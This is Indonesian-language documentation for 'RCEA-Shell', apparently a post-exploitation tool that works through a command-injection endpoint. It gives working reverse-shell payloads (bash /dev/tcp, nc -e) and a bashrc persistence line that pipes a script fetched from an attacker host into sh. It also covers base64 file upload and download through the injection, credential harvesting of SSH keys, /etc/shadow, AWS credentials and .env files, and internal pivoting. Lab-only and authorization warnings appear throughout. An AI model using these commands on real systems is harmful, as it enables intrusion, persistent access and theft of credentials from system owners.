# 📚 Dokumentasi RCEA-Shell Commands

---

## Daftar Command

| Command | Syntax | Deskripsi Singkat |
| :--- | :---: | :--- |
| recheck | recheck | Verifikasi ulang target masih RCE |
| upload | upload <local> <remote> | Upload file dari mesin lokal ke target |
| download | download <remote> <local> | Download file dari target ke mesin lokal |
| revshell | revshell <host> <port> | Kirim payload reverse shell ke listener |
| persistence | persistence | Tanam mekanisme persistence di target |
| harvest | harvest | Kumpulkan info sensitif dari target |
| pivot | pivot <port> | Buka port forwarding / pivot ke jaringan internal |

> ⚠️ Peringatan: Semua command di bawah hanya untuk lab / target yang kamu punya izin. Menggunakan ke target tanpa izin = ilegal (UU ITE, CFAA, dll). Tool ini untuk authorized security testing & education.

---

# 1. recheck

## Deskripsi

> verifikasi ulang bahwa target masih rentan RCE. Berguna kalau sesi shell terputus, atau setelah beberapa waktu, atau setelah target restart.

## Syntax

```bash
RCEA-Shell#: recheck
```

## Cara Kerja

· Kirim payload benign (; echo RCEA_RECHECK_<random>)
· Cek apakah marker muncul di respons
· Kalau muncul → [+] Target masih rentan
· Kalau tidak → [!] Target tidak lagi rentan / endpoint berubah

## Contoh

```bash
RCEA-Shell#: recheck
[*] Mengirim payload verifikasi...
[+] Target masih rentan RCEA
    Endpoint : /ping
    Parameter: host
    Marker   : RCEA_RECHECK_847291
```

## Kapan Dipakai

· Setelah exit lalu masuk lagi
· Setelah target restart / update
· Sebelum menjalankan command berbahaya (upload, persistence, dll)
· Kalau respons shell mulai aneh / timeout

## Catatan

· Command ini tidak mengubah apa pun di target
· Aman dijalankan berulang
· Kalau recheck gagal → jangan lanjut command lain, target mungkin udah di-patch

---

# 2. upload <local> <remote>

## Deskripsi

> Upload file dari mesin lokal (tempat rcea.py jalan) ke target.

## Syntax

```bash
RCEA-Shell#: upload <local_path> <remote_path>
```

## Parameter

| Parameter | Wajib | Deskripsi |
| :--- | :---: | :--- |
| <local_path> | ✅ | Path file di mesin lokal (relatif / absolut) |
| <remote_path> | ✅ | Path tujuan di target |

## Cara Kerja

1. Baca file lokal → encode base64
2. Kirim via payload: ; echo <base64> | base64 -d > <remote_path>
3. Verifikasi: ; ls -la <remote_path> + cek ukuran
4. Kalau base64 terlalu besar → chunk (beberapa request)

## Contoh

```bash
## Upload script shell
RCEA-Shell#: upload ./linpeas.sh /tmp/linpeas.sh
[*] Membaca file lokal: ./linpeas.sh (1.2 MB)
[*] Encode base64...
[*] Mengirim 1.2 MB dalam 12 chunk...
[+] Upload selesai: /tmp/linpeas.sh (1.2 MB)
[*] Verifikasi...
[+] File ada di target: -rw-r--r-- 1 u0_a320 u0_a320 1234567 ...
```

```bash
## Upload script Python
RCEA-Shell#: upload ./exploit.py /data/data/com.termux/files/home/exploit.py
[+] Upload selesai
```

## Batasan

· Ukuran file: tergantung panjang URL / body yang didukung target. Biasanya max ~8KB per request (base64). File besar → chunk otomatis.
· Permission: file yang di-upload biasanya -rw-r--r-- (644). Kalau mau executable → ; chmod +x <remote_path>
· Path: pastikan direktori tujuan ada dan writable

## Troubleshooting

| Gejala | Penyebab | Fix
| :--- | :---: | :--- |
| base64: invalid input | Base64 terpotong | Cek chunk size, kurangi |
| Permission denied | Direktori gak writable | Upload ke /tmp atau home |
| File 0 | byte Payload gagal execute | Cek recheck dulu |
| Timeout | File terlalu besar | Chunk lebih kecil |

## Contoh Lengkap (Upload + Execute)

```bash
RCEA-Shell#: upload ./linpeas.sh /tmp/linpeas.sh
RCEA-Shell#: ; chmod +x /tmp/linpeas.sh
RCEA-Shell#: ; /tmp/linpeas.sh
```

---

# 3. download <remote> <local>

## Deskripsi

> Download file dari target ke mesin lokal.

## Syntax

```bash
RCEA-Shell#: download <remote_path> <local_path>
```

## Parameter

| Parameter | Wajib | Deskripsi |
| :--- | :---: | :--- |
| <remote_path> | ✅ | Path file di target |
| <local_path> | ✅ | Path tujuan di mesin lokal |

## Cara Kerja

1. Kirim payload: ; base64 <remote_path>
2. Parse output → decode base64
3. Tulis ke file lokal
4. Verifikasi ukuran

## Contoh

```bash
## Download /etc/passwd
RCEA-Shell#: download /etc/passwd ./passwd.txt
[*] Mengambil /etc/passwd...
[*] Output base64: 2.3 KB
[+] Download selesai: ./passwd.txt (1.7 KB)
[*] Verifikasi...
[+] OK — 34 baris, 1.7 KB
```

```bash
## Download database
RCEA-Shell#: download /data/data/com.termux/files/home/app.db ./app.db
[+] Download selesai: ./app.db (45 KB)
```

## Batasan

· Ukuran file: sama seperti upload — tergantung output yang bisa dikembalikan endpoint. File besar → chunk.
· Binary file: base64 aman untuk binary, tapi kalau file > beberapa MB, bisa timeout
· Permission: target harus bisa baca file

## Troubleshooting

|Gejala | Penyebab | Fix |
| :--- | :---: | :--- |
| File 0 | byte File gak ada / gak bisa dibaca | Cek ; ls -la <remote> dulu |
| Base64 invalid | Output terpotong | Chunk lebih kecil |
| Timeout | File terlalu besar | Split manual: ; head -c 100000 <file> \| base64 |

## Contoh Lengkap (Baca File Sensitif)

```bash
RCEA-Shell#: download /etc/hostname ./hostname.txt
RCEA-Shell#: download /proc/self/environ ./environ.bin
RCEA-Shell#: download /data/data/com.termux/files/home/.bash_history ./bash_history.txt
```

---

# 4. revshell <host> <port>

## Deskripsi

> Kirim payload reverse shell ke listener yang kamu tentukan. Target akan connect balik ke <host>:<port>.

## Syntax

```bash
RCEA-Shell#: revshell <host> <port>
```

## Parameter

| Parameter | Wajib | Deskripsi |
| :--- | :---: | :--- |
| `<host>` | ✅ | IP listener kamu (yang bisa di-connect target) |
| `<port>` | ✅ | Port listener (mis. 4444, 8080) |

## Cara Kerja

1. Tool kirim payload revshell via endpoint RCE
2. Payload: bash -i >& /dev/tcp/<host>/<port> 0>&1 (atau varian lain)
3. Target execute → connect ke listener
4. Kamu (di terminal lain) dapat shell interaktif

## ⚠️ Prasyarat Penting

· Listener harus jalan DULU sebelum kirim payload
· <host> harus IP yang bisa di-connect target — bukan 127.0.0.1 (kecuali target = mesin sama)
· Target harus bisa outbound TCP ke <host>:<port>

## Contoh Benar

- Terminal 1 — Listener (siapin dulu):

```bash
nc -lvnp 4444
# atau
ncat -lvnp 4444
```

- Terminal 2 — Kirim payload:

```bash
RCEA-Shell#: revshell 192.168.1.10 4444
Sending bash reverse shell...
[+] bash sent
```

- Kembali ke Terminal 1 — dapat shell:

```
Connection from ('192.168.1.5', 54321)
bash: cannot set terminal process group ...
u0_a320@localhost:~$ id
uid=10320(u0_a320) ...
```

## Contoh Salah (jangan diulang)

```bash
## SALAH 1: listener belum jalan
RCEA-Shell#: revshell 192.168.1.10 4444
## → target connect ke port kosong → connection refused → gak ada shell

## SALAH 2: host = 127.0.0.1 (target = mesin sendiri)
RCEA-Shell#: revshell 127.0.0.1 4444
## → target connect ke diri sendiri → bukan revshell (cuma loopback)

w?## SALAH 3: host = IP CGNAT (HP di 4G/5G)
RCEA-Shell#: revshell 105.101.7.193 4444
## → IP itu milik carrier, bukan HP kamu → gak nyampe
```

## Varian Payload (kalau bash gagal)

## Tool biasanya coba fallback:

1. bash -i >& /dev/tcp/<host>/<port> 0>&1
2. sh -i >& /dev/tcp/<host>/<port> 0>&1
3. nc <host> <port> -e /bin/sh
4. python3 -c '...'
5. perl -e '...'
6. php -r '...'

## Troubleshooting

| Gejala | Penyebab | Fix |
| :--- | :---: | :--- |
| bash: /dev/tcp/...: No such file | bash gak support /dev/tcp | Pakai payload sh / python3 |
| nc: command not found | Target gak punya nc | Pakai payload python |
| Connection refused | Listener belum jalan / port salah | Cek ss -tulnp \| grep <port> |
| Connection timed out | Firewall / CGNAT | Pakai VPS atau LAN |
| Dapat shell tapi cd gak persist | Ini pseudo-shell, bukan revshell Payload gak jalan | cek recheck |

## Upgrade Full TTY

## Setelah dapat shell:

```bash
## di shell revshell
python3 -c 'import pty; pty.spawn("/bin/bash")'
## Ctrl+Z (suspend)
## di terminal listener:
stty raw -echo; fg
## Enter 2x
export TERM=xterm-256color
```

---

# 5. persistence

## Deskripsi

> Tanam mekanisme persistence di target — supaya akses RCE tetap ada walau target restart / endpoint di-patch / sesi putus.

## Syntax

```bash
RCEA-Shell#: persistence
```

## Cara Kerja

> Tool akan coba beberapa teknik persistence (tergantung OS & permission):

| Teknik | Cara | Cocok untuk |
| :--- | :---: | :--- |
| Cron | Tambah entry | cron job Linux dengan cron |
| Systemd | Buat service | .service Linux dengan systemd |
| SSH key | Tambah authorized_keys | Linux dengan SSH |
| Bashrc | Append ke ~/.bashrc | Linux user shell |
| Android init | Script di /data/local/tmp | Android (terbatas) |
| Termux boot | ~/.termux/boot/ | script Termux (butuh Termux:Boot) |

## Contoh

```bash
RCEA-Shell#: persistence
[*] Mencoba teknik persistence...
[+] OS: Linux (Android 16, Termux)
[+] User: u0_a320
[+] Home: /data/data/com.termux/files/home
[*] Teknik 1: cron — cron tidak tersedia
[*] Teknik 2: systemd — tidak tersedia (bukan systemd)
[*] Teknik 3: SSH key — SSH tidak tersedia
[*] Teknik 4: bashrc — Mencoba...
[+] Berhasil: menambahkan ke ~/.bashrc
    Payload: curl -s http://attacker/beacon.sh | sh &
[*] Persistence terpasang
```

## ⚠️ Peringatan

· Ini mengubah sistem target — hanya lakukan di lab authorized
· Beberapa teknik butuh root — kalau user u0_a320 (Android sandbox), banyak yang gagal
· Bisa ke-detect oleh EDR / antivirus
· Sulit dihapus kalau gak tahu di mana ditanam
· Di Android, persistence sangat terbatas karena sandbox

## Kapan Dipakai

· Lab yang sengaja di-setup untuk belajar persistence
· Red team engagement yang authorized
· JANGAN di target tanpa izin

## Troubleshooting

| Gejala | Penyebab | Fix |
| :--- | :---: | :--- |
| Permission denied | User gak punya akses | Butuh root / user lain |
| cron: not found | Android gak punya cron | Pakai teknik lain |
| systemd not running | Android/Termux bukan systemd | Skip |
| Semua gagal | Sandbox Android Wajar | persistence terbatas |

## Cara Verifikasi

```bash
# cek cron
RCEA-Shell#: ; crontab -l

# cek bashrc
RCEA-Shell#: ; cat ~/.bashrc | tail -5

# cek systemd
RCEA-Shell#: ; systemctl list-units | grep -i evil
```

---

# 6. harvest

## Deskripsi

> Kumpulkan informasi sensitif dari target — credentials, config, env, file penting.

## Syntax

```bash
RCEA-Shell#: harvest
```

## Cara Kerja

## Tool akan scan & ambil:

| Kategori | Yang Diambil |
| :--- | :--- |
| System info | `uname -a`, `hostname`, `id`, `pwd`, `env` |
| Credentials | `/etc/passwd`, `/etc/shadow` (kalau bisa), `~/.ssh/`, `~/.aws/`, `~/.netrc`, `~/.git-credentials` |
| Config | `.env`, `config.json`, `settings.py`, `wp-config.php`, `web.config` |
| History | `~/.bash_history`, `~/.zsh_history`, `~/.python_history` |
| Keys | `~/.ssh/id_rsa`, `~/.ssh/authorized_keys`, `*.pem`, `*.key` |
| DB | `*.db`, `*.sqlite`, `*.sql` (di direktori umum) |
| Cloud | `~/.aws/credentials`, `~/.gcloud/`, `~/.azure/` |
| App-specific | `wp-config.php`, `.env.local`, `config/database.yml`, dll |

## Contoh

```bash
RCEA-Shell#: harvest
[*] Harvesting target...
[+] System: Linux localhost 6.12.58-android16 aarch64 Android
[+] User: u0_a320 (uid=10320)
[+] Home: /data/data/com.termux/files/home
[*] Cek /etc/passwd... OK (34 baris)
[*] Cek /etc/shadow... permission denied (wajar, bukan root)
[*] Cek ~/.ssh/... tidak ada
[*] Cek ~/.aws/... tidak ada
[*] Cek ~/.bash_history... OK (45 baris)
[*] Cek .env... tidak ada
[*] Cek config.json... tidak ada
[+] Hasil disimpan: ./harvest_20261222_143022/
    ├── system.txt
    ├── passwd.txt
    ├── bash_history.txt
    └── env.txt
```

## Output

- Disimpan ke direktori lokal:

```
./harvest_<timestamp>/
├── system.txt          # uname, hostname, id, pwd
├── passwd.txt          # /etc/passwd
├── shadow.txt          # /etc/shadow (kalau bisa)
├── env.txt             # environment variables
├── bash_history.txt    # ~/.bash_history
├── ssh_keys.txt        # ~/.ssh/* (kalau ada)
├── aws_creds.txt       # ~/.aws/credentials (kalau ada)
├── env_files.txt       # .env, config.json, dll
└── summary.txt         # ringkasan
```

## ⚠️ Peringatan

· Bisa ambil data sensitif — hanya di lab / authorized
· File hasil jangan di-commit ke git publik
· Enkripsi hasil harvest kalau disimpan
· Di Android sandbox, banyak file gak bisa dibaca (permission denied) — wajar

## Kapan Dipakai

· Lab: belajar apa aja yang bisa di-extract dari target
· Red team: fase credential harvesting (authorized)
· JANGAN di target tanpa izin

# Troubleshooting

| Gejala | Penyebab | Fix |
| :--- | :---: | :--- |
| Banyak permission denied | User bukan root | Wajar, lanjut aja |
| Harvest kosong | Target sandbox ketat | Cek manual: `ls -la ~` |
| Timeout | Terlalu banyak file | Batasi scope |

---

# 7. pivot <port>

## Deskripsi

> Buka port forwarding / pivot — supaya kamu bisa akses jaringan internal target dari mesin lokal.

## Syntax

```bash
RCEA-Shell#: pivot <port>
```

## Parameter

| Parameter | Wajib | Deskripsi |
| :--- | :---: | :--- |
| `<port>` | ✅ | Port lokal yang akan di-forward |

## Cara Kerja

## Tool akan:

1. Cek apakah target punya ssh, nc, socat, atau python
2. Pilih metode pivot:
   · SSH tunnel (ssh -L <port>:<internal_host>:<internal_port> target)
   · nc/socat (socat TCP-LISTEN:<port> TCP:<internal_host>:<internal_port>)
   · Python (socket forwarder)
3. Buka port di mesin lokal → forward ke target → forward ke internal

## Contoh

```bash
RCEA-Shell#: pivot 9000
[*] Mencoba pivot...
[+] Metode: python3 socket forwarder
[+] Target: 127.0.0.1:5000
[+] Port lokal: 9000 → target:127.0.0.1:5000
[*] Pivot aktif. Akses: http://127.0.0.1:9000
[*] Tekan Ctrl+C untuk stop
```

## Skenario Pivot

```
Mesin kamu (attacker)
    │
    │  connect ke 127.0.0.1:9000
    ▼
Target (kompromi)
    │
    │  forward ke internal:8080
    ▼
Internal service (gak bisa diakses langsung)
```

## ⚠️ Peringatan

· Pivot = akses ke jaringan internal — hanya di lab / authorized
· Bisa melanggar scope engagement kalau gak hati-hati
· Log & dokumentasi semua pivot

## Kapan Dipakai

· Lab: belajar lateral movement
· Red team: akses internal network (authorized)
· JANGAN di target tanpa izin

# Troubleshooting

| Gejala | Penyebab | Fix |
| :--- | :---: | :--- |
| socat not found | Target gak punya socat | Pakai python fallback |
| Port already in use | Port lokal dipakai | Ganti port |
| Connection refused | Internal service gak jalan | Cek ; curl internal:port dulu |
| Pivot putus | Sesi RCE timeout | Jalankan recheck + ulang |

---

## Ringkasan Alur Penggunaan

- Skenario 1: Verifikasi & Eksplorasi

```bash
RCEA-Shell#: recheck              # pastikan masih RCE
RCEA-Shell#: ; id                 # cek user
RCEA-Shell#: ; uname -a           # cek OS
RCEA-Shell#: harvest              # kumpulkan info
```

- Skenario 2: Upload Tool & Jalankan

```bash
RCEA-Shell#: upload ./linpeas.sh /tmp/linpeas.sh
RCEA-Shell#: ; chmod +x /tmp/linpeas.sh
RCEA-Shell#: ; /tmp/linpeas.sh
```

- Skenario 3: Revshell (butuh listener)

```bash
# Terminal 1
nc -lvnp 4444

# Terminal 2
RCEA-Shell#: revshell 192.168.1.10 4444
```

- Skenario 4: Persistence (lab only)

```bash
RCEA-Shell#: persistence
RCEA-Shell#: ; cat ~/.bashrc | tail -5   # verifikasi
```

- Skenario 5: Pivot ke Internal

```bash
RCEA-Shell#: pivot 9000
# di terminal lain: curl http://127.0.0.1:9000
```

---

# Etika & Legal

| ✅ Boleh | ❌ Gak Boleh |
| :--- | :---: | :--- |                                    | Lab sendiri (DVWA, Vulhub, Termux) | Target orang lain tanpa izin |                                                 | Bug bounty yang authorized | Sistem produksi tanpa kontrak |
| CTF | Infrastruktur publik |
| Red team engagement dengan kontrak | "Iseng" scan internet |                                                        | Belajar di VM lokal | Menggunakan ke device orang lain |

> Ingat: Tool ini powerful. Yang bikin ilegal bukan tool-nya, tapi penggunaan tanpa izin. Selalu punya scope tertulis sebelum jalan.

---
## Troubleshooting Umum
| Command | Gejala | Fix |
| :--- | :---: | :--- |
| recheck | [!] Target tidak rentan | Endpoint berubah / di-patch → scan ulang |
| upload | base64: invalid | Chunk lebih kecil, atau cek koneksi |
| download | File 0 byte | Cek ; ls -la <remote> dulu |
| revshell | Gak ada koneksi | Listener jalan? Host bener? Firewall? |
| persistence | Semua gagal | Sandbox Android / gak ada cron — wajar |
| harvest | Banyak permission denied | User bukan root — wajar |
| pivot | socat not found | Pakai python fallback |

---
